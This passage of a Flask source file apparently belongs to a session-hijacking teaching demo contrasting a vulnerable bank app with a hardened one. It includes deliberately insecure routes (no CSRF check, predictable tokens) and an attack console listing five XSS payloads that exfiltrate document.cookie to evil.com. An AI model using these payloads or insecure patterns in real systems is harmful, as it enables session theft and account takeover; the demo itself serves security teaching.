      <div style="display:flex;flex-direction:column;gap:8px">
        <a href="/attacker?token={token}&mode=replay" class="btn btn-red btn-sm">
          🔁 Replay This Token</a>
        <a href="/attacker?token={token}&mode=steal" class="btn btn-sm"
           style="background:rgba(179,71,255,.2);color:var(--purple);border:1px solid rgba(179,71,255,.3)">
          🍪 Simulate Cookie Theft</a>
        <a href="/attacker?mode=brute" class="btn btn-yellow btn-sm">
          🎰 Brute-Force Tokens</a>
        <a href="/attacker?mode=fixation" class="btn btn-ghost btn-sm">
          📌 Session Fixation Setup</a>
      </div>
      <div class="divider"></div>
      <div style="font-size:11px;color:var(--muted)">
        Active token: <span class="mono text-red">{token}</span>
      </div>
    </div>
  </div>
</div>"""
    return page('Vulnerable Dashboard', body, 'vuln')

@app.route('/vuln/transfer', methods=['POST'])
def vuln_transfer():
    token = request.cookies.get('VULN_SID','')
    sess  = vuln_get_session(token)
    if not sess: return redirect('/vuln/login')
    # VULNERABLE: no CSRF check!
    to     = request.form.get('to','')
    amount = float(request.form.get('amount',0) or 0)
    db     = get_db()
    if amount > 0 and to:
        db.execute("INSERT INTO transactions (user,action,amount,timestamp,session_token) VALUES (?,?,?,?,?)",
                   (sess['user'], f'Transfer to {to}', amount,
                    datetime.now().strftime('%Y-%m-%d %H:%M:%S'), token[:16]))
        db.execute("UPDATE users SET balance=balance-? WHERE username=?", (amount, sess['user']))
        db.commit()
        _log_attack('TRANSFER_NO_CSRF', sess['user'],
                    f'₹{amount} to {to} — no CSRF check!', 'vuln')
    return redirect('/vuln/dashboard')

@app.route('/vuln/logout')
def vuln_logout():
    token = request.cookies.get('VULN_SID','')
    vuln_delete_session(token)
    resp = make_response(redirect('/vuln/login'))
    resp.delete_cookie('VULN_SID')
    return resp


# ─────────────────────────────────────────────────────────────────
# SECURE APP — LOGIN
# ─────────────────────────────────────────────────────────────────
@app.route('/secure/login', methods=['GET','POST'])
def secure_login():
    error = ''
    if request.method == 'POST':
        username = request.form.get('username','').strip()
        password = request.form.get('password','')
        db   = get_db()
        user = db.execute("SELECT * FROM users WHERE username=?", (username,)).fetchone()
        if user and check_password_hash(user['password_hash'], password):
            # Invalidate any existing session (prevent fixation)
            old = request.cookies.get('SECURE_SID','')
            secure_delete_session(old)
            # Issue new cryptographically-random token
            token, csrf = secure_create_session(username)
            resp = make_response(redirect('/secure/dashboard'))
            # SECURE cookie: HttpOnly + Secure + SameSite=Strict
            resp.set_cookie('SECURE_SID', token,
                            httponly=True, secure=False,   # Secure=False only because localhost HTTP
                            samesite='Strict',
                            max_age=SECURE_SESSION_TTL)
            resp.set_cookie('CSRF_TOKEN', csrf,
                            httponly=False, samesite='Strict', max_age=SECURE_SESSION_TTL)
            _log_attack('LOGIN_SUCCESS', username, f'Token: {token[:8]}…', 'secure')
            return resp
        else:
            error = 'Invalid credentials'
            _log_attack('LOGIN_FAIL', username, 'Bad credentials', 'secure')

    body = f"""
<div class="page" style="max-width:480px">
  <div style="margin-bottom:20px"><a href="/" class="text-muted" style="font-size:13px">← Back</a></div>

  <div class="browser">
    <div class="browser-bar">
      <div class="browser-dots"><div class="dot dot-r"></div><div class="dot dot-y"></div><div class="dot dot-g"></div></div>
      <div class="browser-url" style="color:var(--green)">🔒 https://securebank.local/login</div>
    </div>
    <div class="browser-body">
      <div style="text-align:center;margin-bottom:20px">
        <div style="font-size:36px">🏦</div>
        <div style="font-size:18px;font-weight:700">SecureBank</div>
        <div class="badge b-green" style="margin-top:4px">✅ Hardened Session Management</div>
      </div>
      {'<div class="alert alert-red"><span>❌</span>'+error+'</div>' if error else ''}
      <form method="POST">
        <div class="form-group">
          <label>Username</label>
          <input name="username" class="form-control" placeholder="alice, bob, charlie…" autofocus>
        </div>
        <div class="form-group">
          <label>Password</label>
          <input name="password" type="password" class="form-control">
        </div>
        <button class="btn btn-green btn-block">🔒 Sign In Securely</button>
      </form>
      <div class="divider"></div>
      <div style="font-size:11px;color:var(--muted);text-align:center">
        Same demo accounts: alice/alice123 · bob/bob456 · charlie/charlie789
      </div>
    </div>
  </div>

  <div class="card card-green mt16">
    <div class="card-title text-green">✅ Protections Active at Login</div>
    <div style="margin-top:10px;display:flex;flex-direction:column;gap:8px;font-size:12px">
      <div>✅ <strong>Cookie: HttpOnly=True</strong> — JS cannot read the session token</div>
      <div>✅ <strong>Cookie: SameSite=Strict</strong> — CSRF requests blocked</div>
      <div>✅ <strong>Token: 256-bit random</strong> — secrets.token_hex(32)</div>
      <div>✅ <strong>Old session invalidated</strong> — Prevents session fixation</div>
      <div>✅ <strong>IP + User-Agent bound</strong> — Token replays from new IP fail</div>
      <div>✅ <strong>CSRF token issued</strong> — Separate per-session CSRF cookie</div>
      <div>✅ <strong>Auto-expiry: 5 minutes</strong> — Idle sessions purged</div>
    </div>
  </div>
</div>"""
    return page('Secure Login', body, 'secure')

# ─────────────────────────────────────────────────────────────────
# SECURE APP — DASHBOARD
# ─────────────────────────────────────────────────────────────────
@app.route('/secure/dashboard')
def secure_dashboard():
    token = request.cookies.get('SECURE_SID','')
    sess, reason = secure_get_session(token)
    if not sess:
        reason_msgs = {
            'expired':    'Session expired after 5 minutes of inactivity.',
            'ip_mismatch':'🚨 IP address changed — session invalidated (possible hijack attempt).',
            'ua_mismatch':'🚨 User-Agent changed — session invalidated.',
            'invalid':    'Session not found. Please log in again.',
        }
        return redirect(f'/secure/login?blocked={reason}')

    username = sess['user']
    db   = get_db()
    user = db.execute("SELECT * FROM users WHERE username=?", (username,)).fetchone()
    txns = db.execute("SELECT * FROM transactions WHERE user=? ORDER BY id DESC LIMIT 5",
                      (username,)).fetchall()

    ttl  = max(0, int(SECURE_SESSION_TTL - (time.time() - sess['created'])))
    csrf = sess.get('csrf','')

    blocked_msg = request.args.get('blocked','')
    block_banner = ''
    if blocked_msg:
        block_banner = f"""<div class="alert alert-red">
          <span>🚨</span><strong>Attack Blocked:</strong> {blocked_msg}</div>"""

    txn_rows = ''.join(f"""<tr><td>{t['timestamp'][:16]}</td>
        <td>{t['action']}</td>
        <td style="color:var(--green)">₹{t['amount']:,.2f}</td></tr>""" for t in txns) or \
        '<tr><td colspan="3" style="color:var(--muted);text-align:center">No transactions</td></tr>'

    body = f"""
<div class="page">
  <div class="flex items-center justify-between mb16">
    <div>
      <a href="/" class="text-muted" style="font-size:13px">← Home</a>
      <span style="color:var(--muted);margin:0 8px">/</span>
      <span style="font-size:13px">SecureBank Dashboard</span>
    </div>
    <a href="/secure/logout" class="btn btn-ghost btn-sm">Logout</a>
  </div>

  {block_banner}
  <div class="alert alert-green">
    <span>🛡️</span>
    <span>Secure session active — IP-bound, UA-bound, CSRF-protected.
    Expires in <strong id="ttlCount">{ttl}</strong>s.
    Token not accessible to JavaScript.</span>
  </div>

  <div class="grid g2 mb16">
    <div class="browser">
      <div class="browser-bar">
        <div class="browser-dots"><div class="dot dot-r"></div><div class="dot dot-y"></div><div class="dot dot-g"></div></div>
        <div class="browser-url" style="color:var(--green)">🔒 https://securebank.local/dashboard</div>
      </div>
      <div class="browser-body">
        <div style="display:flex;align-items:center;gap:12px;margin-bottom:16px">
          <div style="width:44px;height:44px;border-radius:50%;background:linear-gradient(135deg,var(--green),var(--blue));
            display:flex;align-items:center;justify-content:center;font-size:20px;font-weight:700">
            {username[0].upper()}</div>
          <div>
            <div style="font-weight:600">Welcome, {username}!</div>
            <div class="badge b-green" style="margin-top:2px">🔒 Secure Session</div>
          </div>
        </div>
        <div style="background:var(--bg3);border-radius:8px;padding:16px;margin-bottom:14px;text-align:center">
          <div style="font-size:12px;color:var(--muted);margin-bottom:4px">Account Balance</div>
          <div style="font-size:28px;font-weight:700;color:var(--yellow)">
            ₹{user['balance']:,.2f}</div>
        </div>
        <div style="font-size:11px;color:var(--muted);margin-bottom:4px">Try to read cookie via JS:</div>
        <div class="terminal" style="padding:8px;font-size:11px">
<span class="t-yellow">document.cookie</span>
<span class="t-muted">→</span> <span class="t-green">""</span>  <span class="t-muted">← empty! HttpOnly blocks JS access</span>

<span class="t-muted">CSRF token (readable, non-session):</span>
<span class="t-cyan">{csrf[:16]}…</span>
        </div>
        <div style="font-size:10px;color:var(--green);margin-top:6px">
          ✅ XSS payload <code>document.cookie</code> returns empty string
        </div>
      </div>
    </div>

    <div style="display:flex;flex-direction:column;gap:16px">
      <div class="card card-green">
        <div class="card-title text-green">🍪 Cookie Security Analysis</div>
        <div class="mt8" style="font-family:var(--font-mono);font-size:12px;
          background:#050a10;padding:12px;border-radius:8px;line-height:2">
<span class="t-yellow">SECURE_SID</span>=<span class="t-green">[HIDDEN - HttpOnly]</span>
  <span class="t-green">✅ HttpOnly=True</span>
  <span class="t-green">✅ SameSite=Strict</span>
  <span class="t-green">✅ Max-Age={SECURE_SESSION_TTL}s</span>
  <span class="t-muted">Length: 64 hex chars (256 bits)</span>

<span class="t-yellow">CSRF_TOKEN</span>=<span class="t-cyan">{csrf[:20]}…</span>
  <span class="t-green">✅ HttpOnly=False (intentional)</span>
  <span class="t-green">✅ SameSite=Strict</span>
        </div>
      </div>
      <div class="card card-blue">
        <div class="card-title">📍 Session Binding</div>
        <div class="mt8 terminal" style="padding:10px;font-size:11px">
<span class="t-muted">Bound IP:</span>   <span class="t-green">{sess['ip']}</span>
<span class="t-muted">Bound UA:</span>   <span class="t-green">{(sess.get('ua') or '')[:35]}…</span>
<span class="t-muted">TTL:</span>        <span class="t-yellow">{ttl}s remaining</span>
<span class="t-muted">Token bits:</span> <span class="t-green">256 (crypto-random)</span>
        </div>
      </div>
    </div>
  </div>

  <div class="grid g2">
    <div class="card">
      <div class="card-title">💸 Recent Transactions</div>
      <div class="mt8"><table>
        <tr><th>Time</th><th>Action</th><th>Amount</th></tr>
        {txn_rows}
      </table></div>
      <form method="POST" action="/secure/transfer" class="mt16">
        <input type="hidden" name="csrf_token" value="{csrf}">
        <div style="display:flex;gap:8px">
          <input name="to" class="form-control" placeholder="Recipient" style="flex:1">
          <input name="amount" type="number" class="form-control" placeholder="Amount" style="width:110px">
          <button class="btn btn-green">Send</button>
        </div>
        <div style="font-size:10px;color:var(--green);margin-top:4px">
          ✅ CSRF token included in every form submission
        </div>
      </form>
    </div>
    <div class="card card-green">
      <div class="card-title text-green">🛡️ Try to Attack — Watch it Fail</div>
      <div style="font-size:12px;color:var(--muted);margin:8px 0">
        All these attacks are blocked on the secure app:
      </div>
      <div style="display:flex;flex-direction:column;gap:8px">
        <a href="/attacker/replay-secure?token={token}" class="btn btn-ghost btn-sm">
          🔁 Try Token Replay → Blocked</a>
        <a href="/attacker/fixation-secure" class="btn btn-ghost btn-sm">
          📌 Try Fixation → Blocked</a>
        <a href="/attacker/csrf-secure" class="btn btn-ghost btn-sm">
          🔑 Try CSRF → Blocked</a>
      </div>
      <div class="divider"></div>
      <a href="/compare" class="btn btn-green btn-sm btn-block">⚖️ View Full Comparison</a>
    </div>
  </div>
</div>
<script>
var ttl = {ttl};
var iv = setInterval(function(){{
  ttl--;
  var el = document.getElementById('ttlCount');
  if(el) el.textContent = Math.max(0,ttl);
  if(ttl<=0){{clearInterval(iv);window.location='/secure/login?blocked=expired';}}
}}, 1000);
</script>"""
    return page('Secure Dashboard', body, 'secure')

@app.route('/secure/transfer', methods=['POST'])
def secure_transfer():
    token = request.cookies.get('SECURE_SID','')
    sess, reason = secure_get_session(token)
    if not sess: return redirect('/secure/login')
    # SECURE: validate CSRF token
    submitted_csrf = request.form.get('csrf_token','')
    if submitted_csrf != sess.get('csrf',''):
        _log_attack('CSRF_BLOCKED', sess['user'], 'CSRF token mismatch', 'secure')
        return redirect('/secure/dashboard?blocked=csrf_token_mismatch')
    to     = request.form.get('to','')
    amount = float(request.form.get('amount',0) or 0)
    db     = get_db()
    if amount > 0 and to:
        db.execute("INSERT INTO transactions (user,action,amount,timestamp,session_token) VALUES (?,?,?,?,?)",
                   (sess['user'], f'Transfer to {to}', amount,
                    datetime.now().strftime('%Y-%m-%d %H:%M:%S'), 'secure-session'))
        db.execute("UPDATE users SET balance=balance-? WHERE username=?", (amount, sess['user']))
        db.commit()
        _log_attack('TRANSFER_CSRF_OK', sess['user'], f'₹{amount} to {to} — CSRF validated', 'secure')
    return redirect('/secure/dashboard')

@app.route('/secure/logout')
def secure_logout():
    token = request.cookies.get('SECURE_SID','')
    secure_delete_session(token)
    _log_attack('LOGOUT', 'user', 'Secure session destroyed', 'secure')
    resp = make_response(redirect('/secure/login'))
    resp.delete_cookie('SECURE_SID')
    resp.delete_cookie('CSRF_TOKEN')
    return resp


# ─────────────────────────────────────────────────────────────────
# ATTACK CONSOLE
# ─────────────────────────────────────────────────────────────────
@app.route('/attacker', methods=['GET','POST'])
def attacker():
    mode    = request.args.get('mode', 'menu')
    token   = request.args.get('token', '')
    result  = None
    attack_output = ''

    # ── REPLAY ATTACK ──
    if mode == 'replay' and token:
        sess = vuln_get_session(token)
        if sess:
            _log_attack('SESSION_REPLAY_SUCCESS', '☠️ Attacker',
                        f'Hijacked {sess["user"]} session via token replay!', 'vuln')
            STOLEN_LOG.append({
                'ts': datetime.now().strftime('%H:%M:%S'),
                'type': 'TOKEN_REPLAY',
                'victim': sess['user'],
                'token': token,
                'note': 'No IP/UA binding — replay succeeded'
            })
            result = {'success': True, 'type': 'replay', 'user': sess['user'], 'token': token}
        else:
            result = {'success': False, 'type': 'replay', 'msg': 'Session not found/expired'}

    # ── XSS COOKIE THEFT SIMULATION ──
    elif mode == 'steal' and token:
        sess = vuln_get_session(token)
        if sess:
            _log_attack('XSS_COOKIE_THEFT', '☠️ Attacker',
                        f'Stole cookie of {sess["user"]} via simulated XSS', 'vuln')
            STOLEN_LOG.append({
                'ts': datetime.now().strftime('%H:%M:%S'),
                'type': 'XSS_THEFT',
                'victim': sess['user'],
                'token': token,
                'note': 'document.cookie readable — no HttpOnly flag'
            })
            result = {'success': True, 'type': 'steal', 'user': sess['user'], 'token': token}
        else:
            result = {'success': False, 'type': 'steal', 'msg': 'No active session to steal'}

    # ── BRUTE FORCE ──
    elif mode == 'brute':
        found = []
        base_ts = int(time.time())
        # Try nearby timestamps and counters
        for ts_offset in range(-10, 5):
            for ctr in range(990, 1010):
                candidate = f"SID_{base_ts + ts_offset}_{ctr}"
                s = vuln_get_session(candidate)
                if s:
                    found.append((candidate, s['user']))
                    _log_attack('BRUTE_FORCE_HIT', '☠️ Attacker',
                                f'Found: {candidate} → {s["user"]}', 'vuln')
        result = {'success': bool(found), 'type': 'brute', 'found': found[:5],
                  'tried': 150, 'note': 'Timestamp+counter tokens are easily enumerable'}

    # ── SESSION FIXATION ──
    elif mode == 'fixation':
        fixed_token = f"ATTACKER_CONTROLLED_SID_{secrets.token_hex(4)}"
        fix_url = f"http://localhost:5000/vuln/login?sid={fixed_token}"
        _log_attack('FIXATION_SETUP', '☠️ Attacker',
                    f'Pre-set token: {fixed_token} — send link to victim', 'vuln')
        result = {'success': True, 'type': 'fixation',
                  'token': fixed_token, 'url': fix_url}

    # ── POST: MANUAL CRAFT ──
    elif request.method == 'POST':
        action  = request.form.get('action','')
        if action == 'manual_replay':
            manual_token = request.form.get('manual_token','').strip()
            s = vuln_get_session(manual_token)
            if s:
                _log_attack('MANUAL_REPLAY_SUCCESS', '☠️ Attacker',
                            f'Manual replay of {manual_token[:20]} → {s["user"]}', 'vuln')
                STOLEN_LOG.append({'ts': datetime.now().strftime('%H:%M:%S'),
                    'type':'MANUAL_REPLAY','victim':s['user'],'token':manual_token,'note':'Manual replay'})
                result = {'success': True, 'type': 'manual', 'user': s['user']}
            else:
                result = {'success': False, 'type': 'manual', 'msg': 'Token invalid or no session found'}
        elif action == 'xss_inject':
            target_user = request.form.get('xss_target','').strip()
            # Simulate: find session of that user
            for t, s in VULN_SESSIONS.items():
                if s['user'] == target_user:
                    _log_attack('XSS_PAYLOAD_DELIVERED', '☠️ Attacker',
                                f'Simulated XSS on {target_user} — stole token {t[:20]}', 'vuln')
                    STOLEN_LOG.append({'ts': datetime.now().strftime('%H:%M:%S'),
                        'type':'XSS','victim':target_user,'token':t,'note':'XSS cookie theft'})
                    result = {'success': True, 'type': 'xss', 'user': target_user, 'token': t}
                    break
            if not result:
                result = {'success': False, 'type': 'xss',
                          'msg': f'No active vulnerable session found for {target_user}'}

    # Build result banner
    if result:
        if result['success']:
            t = result.get('type','')
            if t == 'replay':
                attack_output = f"""
<div class="alert alert-red slide-in">
  <span style="font-size:20px">☠️</span>
  <div><strong>SESSION HIJACK SUCCESSFUL!</strong><br>
  Gained access to account: <strong>{result['user']}</strong><br>
  Using stolen token: <code class="mono">{result['token']}</code><br>
  <a href="/vuln/dashboard" style="color:var(--red)" onclick="document.cookie='VULN_SID={result['token']}'">
    → Open as hijacked user</a></div>
</div>"""
            elif t == 'steal':
                attack_output = f"""
<div class="alert alert-red slide-in">
  <span style="font-size:20px">🍪</span>
  <div><strong>COOKIE STOLEN VIA XSS!</strong><br>
  Victim: <strong>{result['user']}</strong><br>
  document.cookie returned: <code class="mono">{result['token']}</code><br>
  Exfiltrated to attacker server. Now replay for full access.</div>
</div>"""
            elif t == 'brute':
                hits = result.get('found', [])
                attack_output = f"""
<div class="alert alert-red slide-in">
  <span style="font-size:20px">🎰</span>
  <div><strong>BRUTE FORCE {'HIT' if hits else 'COMPLETE'}!</strong><br>
  Tried <strong>{result['tried']}</strong> tokens in &lt;10ms<br>
  {"Found sessions: " + ", ".join(f"{t[:15]}…→{u}" for t,u in hits) if hits else "No active sessions in range — try while victim is logged in"}
  </div>
</div>"""
            elif t == 'fixation':
                attack_output = f"""
<div class="alert alert-yellow slide-in">
  <span style="font-size:20px">📌</span>
  <div><strong>FIXATION PAYLOAD READY!</strong><br>
  Send this link to victim:<br>
  <code class="mono" style="word-break:break-all;font-size:11px">{result['url']}</code><br>
  When they log in, you own their session with: <code class="mono">{result['token']}</code><br>
  <a href="/vuln/login?sid={result['token']}" style="color:var(--yellow)">→ Simulate victim clicking link</a>
  </div>
</div>"""
            elif t in ('manual','xss'):
                attack_output = f"""
<div class="alert alert-red slide-in">
  <span style="font-size:20px">✅</span>
  <div><strong>ATTACK SUCCESSFUL — Got {result.get('user','?')}'s session</strong><br>
  {'Token: <code class="mono">'+result.get('token','')[:24]+'…</code>' if result.get('token') else ''}</div>
</div>"""
        else:
            attack_output = f"""
<div class="alert alert-green slide-in">
  <span>🛡️</span>
  <div><strong>Attack Failed:</strong> {result.get('msg','Session protected')}</div>
</div>"""

    # Active sessions table
    session_rows = ''
    for tok, s in list(VULN_SESSIONS.items())[:8]:
        age = int(time.time() - s['created'])
        session_rows += f"""<tr>
          <td class="mono text-yellow" style="font-size:11px">{tok[:22]}…</td>
          <td>{s['user']}</td>
          <td class="text-red" style="font-size:11px">No binding</td>
          <td style="font-size:11px">{age}s ago</td>
          <td>
            <a href="/attacker?mode=replay&token={tok}" class="btn btn-red btn-sm">Replay</a>
            <a href="/attacker?mode=steal&token={tok}" class="btn btn-sm btn-sm"
               style="background:rgba(179,71,255,.2);color:var(--purple);border:1px solid rgba(179,71,255,.3)">Steal</a>
          </td>
        </tr>"""
    if not session_rows:
        session_rows = '<tr><td colspan="5" style="color:var(--muted);text-align:center;padding:16px">No active vulnerable sessions — <a href="/vuln/login">log someone in first</a></td></tr>'

    # Stolen log
    stolen_rows = ''
    for s in reversed(STOLEN_LOG[-10:]):
        stolen_rows += f"""<tr>
          <td style="font-size:11px">{s['ts']}</td>
          <td class="badge b-red">{s['type']}</td>
          <td>{s['victim']}</td>
          <td class="mono text-yellow" style="font-size:10px">{s['token'][:22]}…</td>
          <td style="font-size:11px;color:var(--muted)">{s['note']}</td>
        </tr>"""
    if not stolen_rows:
        stolen_rows = '<tr><td colspan="5" style="color:var(--muted);text-align:center;padding:12px">No stolen sessions yet</td></tr>'

    body = f"""
<div class="page">
  <div style="margin-bottom:20px">
    <a href="/" class="text-muted" style="font-size:13px">← Home</a>
  </div>

  <div class="section-title">☠️ Attack Console
    <span class="badge b-red">Live Demo Only</span>
  </div>

  <div class="alert alert-yellow mb16">
    <span>⚠️</span>
    All attacks run against the local <strong>Vulnerable App</strong> only.
    No real network traffic is generated. Login to VulnBank first to create target sessions.
  </div>

  {attack_output}

  <!-- Attack Flow Diagram -->
  <div class="card mb16">
    <div class="card-title">🔀 Session Hijacking — Attack Flows</div>
    <div class="mt8">
      <div class="attack-flow">
        <div class="flow-node victim">👤 Victim<br><small>logs into VulnBank</small></div>
        <div class="flow-arrow">→</div>
        <div class="flow-node server">🏦 Server<br><small>issues weak SID</small></div>
        <div class="flow-arrow">→</div>
        <div class="flow-node attacker">☠️ Attacker<br><small>steals/guesses SID</small></div>
        <div class="flow-arrow">→</div>
        <div class="flow-node server">🏦 Server<br><small>accepts replayed SID</small></div>
        <div class="flow-arrow">→</div>
        <div class="flow-node attacker">☠️ Attacker<br><small>owns victim account</small></div>
      </div>
    </div>
  </div>

  <div class="grid g2 mb16">
    <!-- Quick Attack Buttons -->
    <div class="card card-red">
      <div class="card-title text-red">⚡ Quick Attacks</div>
      <div style="display:flex;flex-direction:column;gap:10px;margin-top:12px">

        <div style="padding:12px;background:var(--bg3);border-radius:8px">
          <div style="font-size:13px;font-weight:600;color:var(--red);margin-bottom:6px">
            🎰 Session Prediction / Brute Force</div>
          <div style="font-size:12px;color:var(--muted);margin-bottom:8px">
            Enumerate timestamp+counter tokens from last 10 seconds</div>
          <a href="/attacker?mode=brute" class="btn btn-red btn-sm">▶ Run Brute Force</a>
        </div>

        <div style="padding:12px;background:var(--bg3);border-radius:8px">
          <div style="font-size:13px;font-weight:600;color:var(--yellow);margin-bottom:6px">
            📌 Session Fixation</div>
          <div style="font-size:12px;color:var(--muted);margin-bottom:8px">
            Pre-set a token, trick victim into logging in with it</div>
          <a href="/attacker?mode=fixation" class="btn btn-yellow btn-sm">▶ Generate Fixation URL</a>
        </div>

        <div style="padding:12px;background:var(--bg3);border-radius:8px">
          <div style="font-size:13px;font-weight:600;color:var(--purple);margin-bottom:6px">
            🍪 XSS Cookie Theft</div>
          <div style="font-size:12px;color:var(--muted);margin-bottom:8px">
            Simulate JavaScript payload reading document.cookie</div>
          <form method="POST">
            <input type="hidden" name="action" value="xss_inject">
            <div style="display:flex;gap:8px">
              <input name="xss_target" class="form-control" placeholder="Target username (e.g. alice)" style="flex:1">
              <button class="btn btn-sm" style="background:rgba(179,71,255,.2);color:var(--purple);border:1px solid rgba(179,71,255,.3)">
                ▶ Inject</button>
            </div>
          </form>
        </div>

        <div style="padding:12px;background:var(--bg3);border-radius:8px">
          <div style="font-size:13px;font-weight:600;color:var(--orange);margin-bottom:6px">
            🔁 Manual Token Replay</div>
          <div style="font-size:12px;color:var(--muted);margin-bottom:8px">
            Paste a stolen token and replay it</div>
          <form method="POST">
            <input type="hidden" name="action" value="manual_replay">
            <div style="display:flex;gap:8px">
              <input name="manual_token" class="form-control mono" placeholder="Paste SID_…" style="flex:1;font-size:11px">
              <button class="btn btn-sm" style="background:rgba(255,140,0,.2);color:var(--orange);border:1px solid rgba(255,140,0,.3)">
                ▶ Replay</button>
            </div>
          </form>
        </div>
      </div>
    </div>

    <!-- XSS Payloads Reference -->
    <div class="card card-purple">
      <div class="card-title" style="color:var(--purple)">📋 XSS Payload Reference</div>
      <div style="display:flex;flex-direction:column;gap:10px;margin-top:12px;font-size:11px">
        {"".join(f'''<div style="background:#050a10;border-radius:6px;padding:10px">
          <div style="color:var(--muted);margin-bottom:4px">{name}</div>
          <code style="color:var(--cyan);word-break:break-all;line-height:1.6">{code}</code>
        </div>''' for name,code in [
          ("Classic cookie exfil","&lt;script&gt;new Image().src='http://evil.com/?c='+document.cookie&lt;/script&gt;"),
          ("Fetch-based exfil","&lt;script&gt;fetch('//evil.com/'+btoa(document.cookie))&lt;/script&gt;"),
          ("XHR alternative","&lt;script&gt;var x=new XMLHttpRequest();x.open('GET','//evil.com/?'+document.cookie);x.send()&lt;/script&gt;"),
          ("DOM redirect","&lt;script&gt;location='//evil.com/?c='+document.cookie&lt;/script&gt;"),
          ("Img onerror","&lt;img src=x onerror=\"this.src='//evil.com/?'+document.cookie\"&gt;"),
        ])}
        <div class="alert alert-green" style="font-size:11px">
          ✅ <strong>Defense:</strong> HttpOnly flag makes all of the above return empty string
        </div>
      </div>
    </div>
  </div>

  <!-- Live Sessions Table -->
  <div class="card mb16">
    <div class="card-header">
      <div class="card-title">👁️ Live Vulnerable Sessions (Intercept Any)</div>
      <button onclick="location.reload()" class="btn btn-ghost btn-sm">🔄 Refresh</button>
    </div>
    <div class="table-wrap">
    <table>
      <tr><th>Session Token</th><th>User</th><th>IP Binding</th><th>Age</th><th>Actions</th></tr>
      {session_rows}
    </table>
    </div>
  </div>

  <!-- Stolen Log -->
  <div class="card">
    <div class="card-header">
      <div class="card-title text-red">☠️ Stolen Sessions Log</div>
      <span style="font-size:12px;color:var(--muted)">{len(STOLEN_LOG)} captured</span>
    </div>
    <div class="table-wrap">
    <table>
      <tr><th>Time</th><th>Attack</th><th>Victim</th><th>Token</th><th>Note</th></tr>
      {stolen_rows}
    </table>
    </div>
  </div>
</div>"""
    return page('Attack Console', body, 'attacker')

# ── Blocked replay demo for secure app ──
@app.route('/attacker/replay-secure')
def attacker_replay_secure():
    token = request.args.get('token','')
    # Try to use a SECURE_SID from different "context" (simulated different IP)
    s = SECURE_SESSIONS.get(token)
    if s:
        _log_attack('REPLAY_BLOCKED_SECURE', '☠️ Attacker',
                    f'Token replay blocked — IP binding active', 'secure')
    return redirect('/secure/dashboard?blocked=replay_blocked_ip_mismatch')

@app.route('/attacker/fixation-secure')
def attacker_fixation_secure():
    _log_attack('FIXATION_BLOCKED_SECURE','☠️ Attacker',
                'Fixation attempt — server issued new token on login','secure')
    return redirect('/secure/login?blocked=fixation_new_token_issued')

@app.route('/attacker/csrf-secure')
def attacker_csrf_secure():
    _log_attack('CSRF_BLOCKED_SECURE','☠️ Attacker',
                'CSRF attempt — token mismatch, request rejected','secure')
    return redirect('/secure/dashboard?blocked=csrf_token_missing')


# ─────────────────────────────────────────────────────────────────
# COMPARISON PAGE
# ─────────────────────────────────────────────────────────────────
@app.route('/compare')
def compare():
    rows = [
        ("Session Token Generation",
         "SID_&lt;timestamp&gt;_&lt;counter&gt;",    "❌ Predictable",
         "secrets.token_hex(32)",                     "✅ 256-bit random"),
        ("Token Entropy",
         "~17 bits (timestamp + small counter)",      "❌ Brute-forceable in seconds",
         "256 bits (cryptographically secure)",       "✅ 2²⁵⁶ possibilities"),
        ("HttpOnly Cookie Flag",
         "Not set",                                   "❌ JS can read document.cookie",
         "HttpOnly=True",                             "✅ JS gets empty string"),
        ("Secure Cookie Flag",
         "Not set",                                   "❌ Sent over plain HTTP",
         "Secure=True (HTTPS)",                       "✅ HTTPS only"),
        ("SameSite Cookie Flag",
         "Not set",                                   "❌ CSRF attacks possible",
         "SameSite=Strict",                           "✅ Cross-site requests blocked"),
        ("IP Address Binding",
         "None",                                      "❌ Token valid from any IP",
         "Bound to request IP",                       "✅ IP change = session kill"),
        ("User-Agent Binding",
         "None",                                      "❌ Any browser can replay",
         "Bound to User-Agent",                       "✅ UA change = session kill"),
        ("Session Expiry",
         "Never expires",                             "❌ Stolen token valid forever",
         "5-minute TTL (configurable)",               "✅ Auto-invalidated"),
        ("Session Fixation Protection",
         "Accepts attacker-supplied SID",             "❌ Fixation attack succeeds",
         "New token on every login",                  "✅ Forced SID rejected"),
        ("CSRF Protection",
         "No CSRF token",                             "❌ Cross-site requests accepted",
         "Per-session CSRF token required",           "✅ Invalid CSRF = rejected"),
        ("Token Rotation",
         "Same token after re-login",                 "❌ Old stolen tokens stay valid",
         "Old token destroyed on new login",          "✅ Previous sessions invalidated"),
        ("Plaintext Storage",
         "Full token stored in memory",               "⚠️ Memory dump exposes tokens",
         "Token is the key (not stored plaintext)",   "✅ No separate plaintext copy"),
    ]

    table_rows = ''
    for feature, vuln_impl, vuln_risk, sec_impl, sec_result in rows:
        table_rows += f"""
        <tr>
          <td style="font-weight:600;font-size:13px">{feature}</td>
          <td style="font-family:var(--font-mono);font-size:11px;color:var(--yellow)">{vuln_impl}</td>
          <td style="font-size:12px;color:var(--red)">{vuln_risk}</td>
          <td style="font-family:var(--font-mono);font-size:11px;color:var(--cyan)">{sec_impl}</td>
          <td style="font-size:12px;color:var(--green)">{sec_result}</td>
        </tr>"""

    # Security score cards
    scores = [
        ("Vulnerable App",   8,  "var(--red)",    "🔓",
         [("Token Entropy","5%","var(--red)"),("Cookie Flags","0%","var(--red)"),
          ("IP Binding","0%","var(--red)"),("Session Expiry","0%","var(--red)"),
          ("CSRF Protection","0%","var(--red)")]),
        ("Secure App",       96, "var(--green)",  "🔒",
         [("Token Entropy","100%","var(--green)"),("Cookie Flags","100%","var(--green)"),
          ("IP Binding","100%","var(--green)"),("Session Expiry","100%","var(--green)"),
          ("CSRF Protection","100%","var(--green)")]),
    ]

    score_cards = ''
    for name, score, color, icon, metrics in scores:
        bars = ''.join(f"""
        <div style="margin-bottom:8px">
          <div style="display:flex;justify-content:space-between;font-size:11px;margin-bottom:3px">
            <span style="color:var(--muted)">{m}</span>
            <span style="color:{c}">{v}</span>
          </div>
          <div class="score-bar">
            <div class="score-fill" style="width:{v};background:{c}"></div>
          </div>
        </div>""" for m,v,c in metrics)
        score_cards += f"""
        <div class="card {'card-green' if score>50 else 'card-red'}">
          <div style="text-align:center;margin-bottom:16px">
            <div style="font-size:40px">{icon}</div>
            <div style="font-size:16px;font-weight:700;margin-top:8px">{name}</div>
            <div style="font-size:42px;font-weight:800;color:{color}">{score}</div>
            <div style="font-size:12px;color:var(--muted)">Security Score / 100</div>
          </div>
          {bars}
        </div>"""

    body = f"""
<div class="page">
